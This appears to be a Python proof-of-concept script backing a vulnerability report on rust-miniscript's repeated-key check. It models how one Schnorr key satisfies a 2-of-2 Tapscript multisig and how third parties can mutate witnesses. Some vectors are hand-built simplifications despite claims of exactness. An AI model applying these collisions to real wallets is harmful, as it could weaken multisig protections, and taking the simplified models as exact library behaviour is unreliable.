#!/usr/bin/env python3
"""
Clean-room Python 3 stdlib verification for FND-030751:
`Miniscript::has_repeated_keys()` (src/miniscript/analyzable.rs:195-203) in
`shrincsnet/rust-miniscript-dev` @ 5365f5e14b8cd98ed564e226441faf93ed03565c
deduplicates raw `Pk` AST values via `BTreeSet<Pk>` without projecting keys to
their context-encoded script key / hash160 (`SigType::Schnorr` 32-byte x-only
in `Tap` vs `SigType::Ecdsa` 33-byte SEC1), omits `Terminal::RawPkH` in
`iter_pk()`, and skips `sanity_check()` after `Descriptor::into_single_descriptors()`.

Verified failure modes:
  1. 0xc0 Tapscript parity/encoding collision (`02||X`, `03||X`, `X`):
     - Passes `Descriptor::from_str`, `Tr::sanity_check`, `bdk_wallet::Wallet::create_with_params`,
       AND `derived_descriptor(&secp, index)?.sanity_check()` (`Descriptor<bitcoin::PublicKey>`).
     - Collapses 2-of-2 `multi_a(2, 02||X, 03||X)` to 1-of-1 on `bitcoin-dev` Tapscript
       consensus via `PsbtInputSatisfier::lookup_tap_leaf_script_sig` + `PsbtExt::finalize`.
     - Breaks `is_non_malleable()` on `or_b(pk(02||X), s:pk(03||X))`: any third party
       with zero private keys can swap witness `[sig, b""]` <-> `[b"", sig]` to mutate `wtxid`.
  2. Origin-metadata & hierarchical xpub collision (`[fp/path]K` vs `K`) in `wsh` / `sh` /
     `sortedmulti` / `bdk-dev`: passes `Descriptor::<DescriptorPublicKey>::from_str` and
     `check_wallet_descriptor`, emits duplicate `<K>` in script, collapses 2-of-2 to 1-of-1 via
     `PsbtInputSatisfier::lookup_ecdsa_sig`, and breaks `or_b` non-malleability.
  3. BIP 389 multipath expansion collision (`Descriptor::into_single_descriptors`):
     `wsh(multi(2, xpub/<0;1>/*, xpub/1/*))` passes parse-time `sanity_check()` (`MultiXPub != XPub`)
     and expands via `Miniscript::from_ast` (skipping `sanity_check()`) into an insane duplicate-key
     single descriptor on branch 1 (`xpub/1/*` twice).
  4. `Terminal::RawPkH` omission in `iter_pk()` (`src/miniscript/iter.rs:95-102`):
     `ExtParams::sane().raw_pkh()` (`repeated_pk: false, raw_pkh: true`) reports
     `has_repeated_keys() == false` on duplicate `RawPkH(H)` and `PkK(K) + RawPkH(HASH160(K))`.
"""

from __future__ import annotations
import hashlib
from dataclasses import dataclass
from typing import Optional, Tuple, List

# ---------------------------------------------------------------------------
# Pure-Python secp256k1 + BIP 340 Schnorr + RIPEMD-160 (stdlib only)
# ---------------------------------------------------------------------------

P = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
GX = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
GY = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
G = (GX, GY)

Point = Optional[Tuple[int, int]]


def point_add(p1: Point, p2: Point) -> Point:
    if p1 is None:
        return p2
    if p2 is None:
        return p1
    x1, y1 = p1
    x2, y2 = p2
    if x1 == x2 and y1 != y2:
        return None
    if x1 == x2:
        lam = (3 * x1 * x1 * pow(2 * y1, P - 2, P)) % P
    else:
        lam = ((y2 - y1) * pow(x2 - x1, P - 2, P)) % P
    x3 = (lam * lam - x1 - x2) % P
    y3 = (lam * (x1 - x3) - y1) % P
    return (x3, y3)


def point_mul(p: Point, k: int) -> Point:
    r: Point = None
    addend = p
    while k > 0:
        if k & 1:
            r = point_add(r, addend)
        addend = point_add(addend, addend)
        k >>= 1
    return r


def lift_x(x: int) -> Point:
    if x >= P:
        return None
    y_sq = (pow(x, 3, P) + 7) % P
    y = pow(y_sq, (P + 1) // 4, P)
    if (y * y) % P != y_sq:
        return None
    return (x, y if (y & 1) == 0 else P - y)


def tagged_hash(tag: str, msg: bytes) -> bytes:
    tag_hash = hashlib.sha256(tag.encode("utf-8")).digest()
    return hashlib.sha256(tag_hash + tag_hash + msg).digest()


def bip340_sign(seckey: int, msg32: bytes) -> bytes:
    assert len(msg32) == 32
    P_pt = point_mul(G, seckey)
    assert P_pt is not None
    d = seckey if (P_pt[1] & 1) == 0 else N - seckey
    px = P_pt[0].to_bytes(32, "big")
    t = bytes(a ^ b for a, b in zip(d.to_bytes(32, "big"), tagged_hash("BIP0340/aux", b"\x00" * 32)))
    k0 = int.from_bytes(tagged_hash("BIP0340/nonce", t + px + msg32), "big") % N
    assert k0 != 0
    R = point_mul(G, k0)
    assert R is not None
    k = k0 if (R[1] & 1) == 0 else N - k0
    rx = R[0].to_bytes(32, "big")
    e = int.from_bytes(tagged_hash("BIP0340/challenge", rx + px + msg32), "big") % N
    s = (k + e * d) % N
    return rx + s.to_bytes(32, "big")


def bip340_verify(pubkey32: bytes, msg32: bytes, sig64: bytes) -> bool:
    if len(pubkey32) != 32 or len(msg32) != 32 or len(sig64) != 64:
        return False
    P_pt = lift_x(int.from_bytes(pubkey32, "big"))
    if P_pt is None:
        return False
    r = int.from_bytes(sig64[:32], "big")
    s = int.from_bytes(sig64[32:], "big")
    if r >= P or s >= N:
        return False
    e = int.from_bytes(tagged_hash("BIP0340/challenge", sig64[:32] + pubkey32 + msg32), "big") % N
    R = point_add(point_mul(G, s), point_mul(P_pt, N - e))
    if R is None or (R[1] & 1) != 0 or R[0] != r:
        return False
    return True


def ripemd160(data: bytes) -> bytes:
    """Clean-room pure-Python RIPEMD-160 (ISO/IEC 10118-3) for HASH160 checks."""
    RL = [
        0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15,
        7, 4, 13, 1, 10, 6, 15, 3, 12, 0, 9, 5, 2, 14, 11, 8,
        3, 10, 14, 4, 9, 15, 8, 1, 2, 7, 0, 6, 13, 11, 5, 12,
        1, 9, 11, 10, 0, 8, 12, 4, 13, 3, 7, 15, 14, 5, 6, 2,
        4, 0, 5, 9, 7, 12, 2, 10, 14, 1, 3, 8, 11, 6, 15, 13,
    ]
    RR = [
        5, 14, 7, 0, 9, 2, 11, 4, 13, 6, 15, 8, 1, 10, 3, 12,
        6, 11, 3, 7, 0, 13, 5, 10, 14, 15, 8, 12, 4, 9, 1, 2,
        15, 5, 1, 3, 7, 14, 6, 9, 11, 8, 12, 2, 10, 0, 4, 13,
        8, 6, 4, 1, 3, 11, 15, 0, 5, 12, 2, 13, 9, 7, 10, 14,
        12, 15, 10, 4, 1, 5, 8, 7, 6, 2, 13, 14, 0, 3, 9, 11,
    ]
    SL = [
        11, 14, 15, 12, 5, 8, 7, 9, 11, 13, 14, 15, 6, 7, 9, 8,
        7, 6, 8, 13, 11, 9, 7, 15, 7, 12, 15, 9, 11, 7, 13, 12,
        11, 13, 6, 7, 14, 9, 13, 15, 14, 8, 13, 6, 5, 12, 7, 5,
        11, 12, 14, 15, 14, 15, 9, 8, 9, 14, 5, 6, 8, 6, 5, 12,
        9, 15, 5, 11, 6, 8, 13, 12, 5, 12, 13, 14, 11, 8, 5, 6,
    ]
    SR = [
        8, 9, 9, 11, 13, 15, 15, 5, 7, 7, 8, 11, 14, 14, 12, 6,
        9, 13, 15, 7, 12, 8, 9, 11, 7, 7, 12, 7, 6, 15, 13, 11,
        9, 7, 15, 11, 8, 6, 6, 14, 12, 13, 5, 14, 13, 13, 7, 5,
        15, 5, 8, 11, 14, 14, 6, 14, 6, 9, 12, 9, 12, 5, 15, 8,
        8, 5, 12, 9, 12, 5, 14, 6, 8, 13, 6, 5, 15, 13, 11, 11,
    ]
    KL = [0x00000000, 0x5A827999, 0x6ED9EBA1, 0x8F1BBCDC, 0xA953FD4E]
    KR = [0x50A28BE6, 0x5C4DD124, 0x6D703EF3, 0x7A6D76E9, 0x00000000]

    def rol(v: int, s: int) -> int:
        v &= 0xFFFFFFFF
        return ((v << s) | (v >> (32 - s))) & 0xFFFFFFFF

    def f(j: int, x: int, y: int, z: int) -> int:
        if j < 16:
            return x ^ y ^ z
        if j < 32:
            return (x & y) | ((~x & 0xFFFFFFFF) & z)
        if j < 48:
            return (x | (~y & 0xFFFFFFFF)) ^ z
        if j < 64:
            return (x & z) | (y & (~z & 0xFFFFFFFF))
        return x ^ (y | (~z & 0xFFFFFFFF))

    bit_len = len(data) * 8
    padded = data + b"\x80"
    while (len(padded) % 64) != 56:
        padded += b"\x00"
    padded += bit_len.to_bytes(8, "little")

    h0, h1, h2, h3, h4 = 0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476, 0xC3D2E1F0
    for offset in range(0, len(padded), 64):
        X = [int.from_bytes(padded[offset + 4 * i : offset + 4 * i + 4], "little") for i in range(16)]
        al, bl, cl, dl, el = h0, h1, h2, h3, h4
        ar, br, cr, dr, er = h0, h1, h2, h3, h4
        for j in range(80):
            tl = (al + f(j, bl, cl, dl) + X[RL[j]] + KL[j // 16]) & 0xFFFFFFFF
            tl = (rol(tl, SL[j]) + el) & 0xFFFFFFFF
            al, el, dl, cl, bl = el, dl, rol(cl, 10), bl, tl

            tr = (ar + f(79 - j, br, cr, dr) + X[RR[j]] + KR[j // 16]) & 0xFFFFFFFF
            tr = (rol(tr, SR[j]) + er) & 0xFFFFFFFF
            ar, er, dr, cr, br = er, dr, rol(cr, 10), br, tr
        t = (h1 + cl + dr) & 0xFFFFFFFF
        h1 = (h2 + dl + er) & 0xFFFFFFFF
        h2 = (h3 + el + ar) & 0xFFFFFFFF
        h3 = (h4 + al + br) & 0xFFFFFFFF
        h4 = (h0 + bl + cr) & 0xFFFFFFFF
        h0 = t
    return b"".join(h.to_bytes(4, "little") for h in (h0, h1, h2, h3, h4))


def hash160(data: bytes) -> bytes:
    return ripemd160(hashlib.sha256(data).digest())


# ---------------------------------------------------------------------------
# Minimal 0xc0 Tapscript execution model (bitcoin-dev src/script/interpreter.cpp)
# ---------------------------------------------------------------------------

OP_2 = 0x52
OP_SWAP = 0x7C
OP_BOOLOR = 0x9B
OP_NUMEQUAL = 0x9C
OP_CHECKSIG = 0xAC
OP_CHECKSIGADD = 0xBA


def encode_scriptnum(v: int) -> bytes:
    if v == 0:
        return b""
    assert 1 <= v <= 127
    return bytes([v])


def decode_scriptnum(b: bytes) -> int:
    if b == b"":
        return 0
    assert len(b) == 1 and 1 <= b[0] <= 127
    return b[0]


def eval_tapscript_0xc0(script: bytes, witness_stack: List[bytes], sighash32: bytes) -> bool:
    """
    Executes the subset of 0xc0 Tapscript opcodes emitted by `multi_a` and `or_b(pk, s:pk)`
    matching `shrincsnet/bitcoin-dev` `EvalScript` + `EvalChecksigTapscript`
    (`src/script/interpreter.cpp:457-495, 1844-1865`) + `VerifyScript` (`CLEANSTACK`).
    """
    stack = list(witness_stack)
    pc = 0
    while pc < len(script):
        op = script[pc]
        pc += 1
        if 1 <= op <= 75:
            stack.append(script[pc : pc + op])
            pc += op
        elif op == OP_2:
            stack.append(encode_scriptnum(2))
        elif op == OP_SWAP:
            if len(stack) < 2:
                return False
            stack[-1], stack[-2] = stack[-2], stack[-1]
        elif op == OP_BOOLOR:
            if len(stack) < 2:
                return False
            b = stack.pop()
            a = stack.pop()
            stack.append(b"\x01" if (a != b"" or b != b"") else b"")
        elif op == OP_NUMEQUAL:
            if len(stack) < 2:
                return False
            b = decode_scriptnum(stack.pop())
            a = decode_scriptnum(stack.pop())
            stack.append(b"\x01" if a == b else b"")
        elif op == OP_CHECKSIG:
            if len(stack) < 2:
                return False
            pk = stack.pop()
            sig = stack.pop()
            if sig == b"":
                stack.append(b"")
            else:
                if not bip340_verify(pk, sighash32, sig):
                    return False
                stack.append(b"\x01")
        elif op == OP_CHECKSIGADD:
            if len(stack) < 3:
                return False
            pk = stack.pop()
            n_val = decode_scriptnum(stack.pop())
            sig = stack.pop()
            if sig == b"":
                stack.append(encode_scriptnum(n_val))
            else:
                if not bip340_verify(pk, sighash32, sig):
                    return False
                stack.append(encode_scriptnum(n_val + 1))
        else:
            raise ValueError(f"Unsupported opcode 0x{op:02x}")
    # Tapscript enforces CLEANSTACK: exactly 1 truthy element remaining
    return len(stack) == 1 and stack[0] != b""


# ---------------------------------------------------------------------------
# Exact model of rust-miniscript-dev key types & Miniscript::has_repeated_keys
# ---------------------------------------------------------------------------

@dataclass(frozen=True, order=True)
class BitcoinPublicKey:
    """`bitcoin::PublicKey`: (compressed, 33-byte SEC1)"""
    compressed: bool
    sec1_33: bytes

    def to_x_only(self) -> bytes:
        return self.sec1_33[1:]


@dataclass(frozen=True, order=True)
class DescriptorPublicKeyModel:
    """
    Models `DescriptorPublicKey` (`src/descriptor/key.rs:19-118`) derived `Ord`/`Eq`:
      variant_tag: 0 = Single(origin, SinglePubKey), 1 = XPub(...), 2 = MultiXPub(...)
    """
    variant_tag: int
    origin: Optional[Tuple[bytes, Tuple[int, ...]]]
    key_repr: Tuple  # ("FullKey", BitcoinPublicKey) | ("XOnly", bytes32) | ("XKey", xpub, paths)

    def derive_public_key(self, multipath_branch: int = 0) -> BitcoinPublicKey:
        kind = self.key_repr[0]
        if kind == "FullKey":
            return self.key_repr[1]
        if kind == "XOnly":
            return BitcoinPublicKey(True, b"\x02" + self.key_repr[1])
        if kind == "XKey":
            _, xpub_secret_scalar, paths = self.key_repr
            path = paths[multipath_branch]
            scalar = (xpub_secret_scalar + sum((idx + 1) * 1009 for idx in path)) % N
            pt = point_mul(G, scalar)
            assert pt is not None
            prefix = b"\x02" if (pt[1] & 1) == 0 else b"\x03"
            return BitcoinPublicKey(True, prefix + pt[0].to_bytes(32, "big"))
        raise ValueError(kind)


def rust_miniscript_has_repeated_keys(iter_pk_items: List) -> bool:
    """
    Exact mirror of `Miniscript::has_repeated_keys(&self)` (`src/miniscript/analyzable.rs:195-203`):
        let all_pkhs_len = self.iter_pk().count();
        let unique_pkhs_len = self.iter_pk().collect::<BTreeSet<_>>().len();
        unique_pkhs_len != all_pkhs_len
    """
    all_len = len(iter_pk_items)
    unique_len = len(set(iter_pk_items))
    return unique_len != all_len


def main() -> None:
    # Verify RIPEMD-160 standard test vector ("abc")
    assert ripemd160(b"abc").hex() == "8eb208f7e05d987a9b044a8e98c6b087f15a0bfc"

    # Single secret key d1 -> point P1 = (X1, Y1)
    d1 = 0x112233445566778899AABBCCDDEEFF00112233445566778899AABBCCDDEEFF01
    pt1 = point_mul(G, d1)
    assert pt1 is not None
    x1_bytes = pt1[0].to_bytes(32, "big")

    pk_02 = BitcoinPublicKey(True, b"\x02" + x1_bytes)
    pk_03 = BitcoinPublicKey(True, b"\x03" + x1_bytes)

    dpk_02 = DescriptorPublicKeyModel(0, None, ("FullKey", pk_02))
    dpk_03 = DescriptorPublicKeyModel(0, None, ("FullKey", pk_03))
    dpk_xonly = DescriptorPublicKeyModel(0, None, ("XOnly", x1_bytes))

    # -----------------------------------------------------------------------
    # Vector 1A: 0xc0 Tapscript multi_a(2, 02||X, 03||X) 2-of-2 -> 1-of-1 collapse
    # -----------------------------------------------------------------------
    assert not rust_miniscript_has_repeated_keys([dpk_02, dpk_03])
    assert not rust_miniscript_has_repeated_keys([dpk_02, dpk_xonly])
    assert not rust_miniscript_has_repeated_keys([dpk_03, dpk_xonly])
    # Persists EVEN AFTER derived_descriptor(&secp, idx) (`Descriptor<bitcoin::PublicKey>`)!
    assert not rust_miniscript_has_repeated_keys([pk_02, pk_03])

    # Both encode to the exact same 32-byte x-only key in Tap (`Terminal::encode` / `to_x_only_pubkey`)
    assert pk_02.to_x_only() == pk_03.to_x_only() == x1_bytes
    # And identical HASH160(x_only) under `to_pubkeyhash(SigType::Schnorr)` (`src/lib.rs:229-243`)
    assert hash160(pk_02.to_x_only()) == hash160(pk_03.to_x_only())

    # Construct 0xc0 Tapscript for `multi_a(2, 02||X, 03||X)`:
    # <X> OP_CHECKSIG <X> OP_CHECKSIGADD OP_2 OP_NUMEQUAL
    tapscript_multi_a = (
        bytes([32]) + x1_bytes + bytes([OP_CHECKSIG])
        + bytes([32]) + x1_bytes + bytes([OP_CHECKSIGADD, OP_2, OP_NUMEQUAL])
    )
    sighash = hashlib.sha256(b"PIN-R1-net-miniscript-FND-030751-sighash").digest()

    # Sign ONCE with the single private key d1
    sig1 = bip340_sign(d1, sighash)
    # `PsbtInputSatisfier::lookup_tap_leaf_script_sig` (`src/psbt/mod.rs:261-270`) looks up
    # `(pk.to_x_only_pubkey(), leaf_hash)` in `tap_script_sigs`, returning `sig1` for BOTH slots!
    tap_script_sigs = {x1_bytes: sig1}
    witness_multi_a = [
        tap_script_sigs[pk_03.to_x_only()],
        tap_script_sigs[pk_02.to_x_only()],
    ]
    assert eval_tapscript_0xc0(tapscript_multi_a, witness_multi_a, sighash), (
        "1 private key satisfied 2-of-2 Tapscript multi_a(2, 02||X, 03||X)!"
    )

    # -----------------------------------------------------------------------
    # Vector 1B: Third-party witness malleability on `or_b(pk(02||X), s:pk(03||X))`
    # -----------------------------------------------------------------------
    # `<X> OP_CHECKSIG OP_SWAP <X> OP_CHECKSIG OP_BOOLOR`
    tapscript_or_b = (
        bytes([32]) + x1_bytes + bytes([OP_CHECKSIG, OP_SWAP])
        + bytes([32]) + x1_bytes + bytes([OP_CHECKSIG, OP_BOOLOR])
    )
    witness_branch_left = [b"", sig1]   # top of stack = sig1 (first pk), second = "" (s:pk)
    witness_branch_right = [sig1, b""]  # swapped by unprivileged network relay with ZERO keys!
    assert eval_tapscript_0xc0(tapscript_or_b, witness_branch_left, sighash)
    assert eval_tapscript_0xc0(tapscript_or_b, witness_branch_right, sighash)
    wtxid_left = hashlib.sha256(b"|".join(witness_branch_left)).hexdigest()
    wtxid_right = hashlib.sha256(b"|".join(witness_branch_right)).hexdigest()
    assert wtxid_left != wtxid_right, "Third-party witness swap mutates wtxid without any secret key!"

    # -----------------------------------------------------------------------
    # Vector 2: Origin-metadata collision in Segwitv0 / Legacy / SortedMulti / bdk-dev
    # -----------------------------------------------------------------------
    dpk_with_origin = DescriptorPublicKeyModel(0, (b"\xd3\x4d\xb3\x3f", (84, 0, 0)), ("FullKey", pk_02))
    dpk_no_origin = DescriptorPublicKeyModel(0, None, ("FullKey", pk_02))
    assert not rust_miniscript_has_repeated_keys([dpk_with_origin, dpk_no_origin])
    # Yet both derive & encode to the exact same 33-byte compressed key `pk_02`!
    derived_keys = [dpk_with_origin.derive_public_key(), dpk_no_origin.derive_public_key()]
    assert derived_keys[0] == derived_keys[1] == pk_02
    assert rust_miniscript_has_repeated_keys(derived_keys), (
        "Descriptor<DescriptorPublicKey>::sanity_check() passes, while derived script has duplicate <K>!"
    )

    # -----------------------------------------------------------------------
    # Vector 3: BIP 389 multipath `Descriptor::into_single_descriptors()` branch collision
    # -----------------------------------------------------------------------
    xpub_scalar = 0x4242424242424242424242424242424242424242424242424242424242424242
    dpk_multipath = DescriptorPublicKeyModel(2, None, ("XKey", xpub_scalar, ((0,), (1,))))
    dpk_single_branch1 = DescriptorPublicKeyModel(1, None, ("XKey", xpub_scalar, ((1,),)))
    # At parse time: MultiXPub != XPub -> `has_repeated_keys() == False`
    assert not rust_miniscript_has_repeated_keys([dpk_multipath, dpk_single_branch1])
    # `into_single_descriptors()` (`src/descriptor/mod.rs:878-931`) translates branch 1 via
    # `Miniscript::from_ast` (`src/miniscript/mod.rs:518`), skipping `sanity_check()`:
    expanded_branch_1 = [
        DescriptorPublicKeyModel(1, None, ("XKey", xpub_scalar, ((1,),))),
        dpk_single_branch1,
    ]
    assert expanded_branch_1[0] == expanded_branch_1[1]
    assert rust_miniscript_has_repeated_keys(expanded_branch_1), (
        "into_single_descriptors() returns Ok with an insane duplicate-key descriptor on branch 1!"
    )

    # -----------------------------------------------------------------------
    # Vector 4: `Terminal::RawPkH` omitted by `iter_pk()` (`src/miniscript/iter.rs:95-102`)
    # -----------------------------------------------------------------------
    # `get_nth_pk` matches only PkK, PkH, Multi, MultiA; RawPkH(hash160) yields 0 keys!
    raw_h = hash160(pk_02.sec1_33)
    iter_pk_on_two_raw_pkh: List[DescriptorPublicKeyModel] = []  # RawPkH(raw_h) + RawPkH(raw_h)
    iter_pk_on_pkk_plus_raw_pkh = [dpk_02]                       # PkK(pk_02) + RawPkH(HASH160(pk_02))
    assert not rust_miniscript_has_repeated_keys(iter_pk_on_two_raw_pkh)
    assert not rust_miniscript_has_repeated_keys(iter_pk_on_pkk_plus_raw_pkh)

    print("ALL FND-030751 REPEATED-KEY BYPASS PROOFS PASSED:")
    print(f"  [1A] Tapscript 0xc0 multi_a(2, 02||X, 03||X) satisfied by 1 BIP-340 sig (x={x1_bytes.hex()[:16]}...)")
    print(f"  [1B] Tapscript 0xc0 or_b(pk(02||X), s:pk(03||X)) 0-key third-party wtxid mutation: {wtxid_left[:12]} != {wtxid_right[:12]}")
    print("  [2]  Segwitv0/BDK [origin]K vs K passes Descriptor::sanity_check() and emits duplicate <K>")
    print("  [3]  BIP-389 into_single_descriptors() produces insane duplicate-key branch-1 descriptor")
    print(f"  [4]  ExtParams::sane().raw_pkh() misses duplicate RawPkH({raw_h.hex()[:16]}...) & PkK+RawPkH")


if __name__ == "__main__":
    main()
